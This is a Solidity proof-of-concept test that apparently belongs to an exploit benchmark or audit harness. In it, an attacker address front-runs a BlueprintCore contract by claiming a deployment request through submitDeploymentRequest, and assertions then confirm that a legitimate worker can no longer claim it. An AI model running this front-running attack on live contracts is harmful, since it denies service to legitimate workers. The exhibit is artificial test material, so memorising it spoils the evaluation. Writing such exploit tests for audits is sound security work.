// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address legitWorker = address(0xBEEF);
        address attacker = address(0xBAD);
        _attacker(attacker);

        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");

        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal-one", "https://srv");
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal-two", "https://srv");

        // Probe before: legitimate worker claims request1 successfully.
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid1, req1
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("workerClaim", address(blueprint), data1);
        assertTrue(okBefore, "legit claim before attack failed");

        // Attacker front-runs and claims request2.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: legitimate worker cannot claim the fresh request2.
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid2, req2
        );
        vm.prank(legitWorker);
        bool okAfter = _probe("workerClaim", address(blueprint), data2);
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
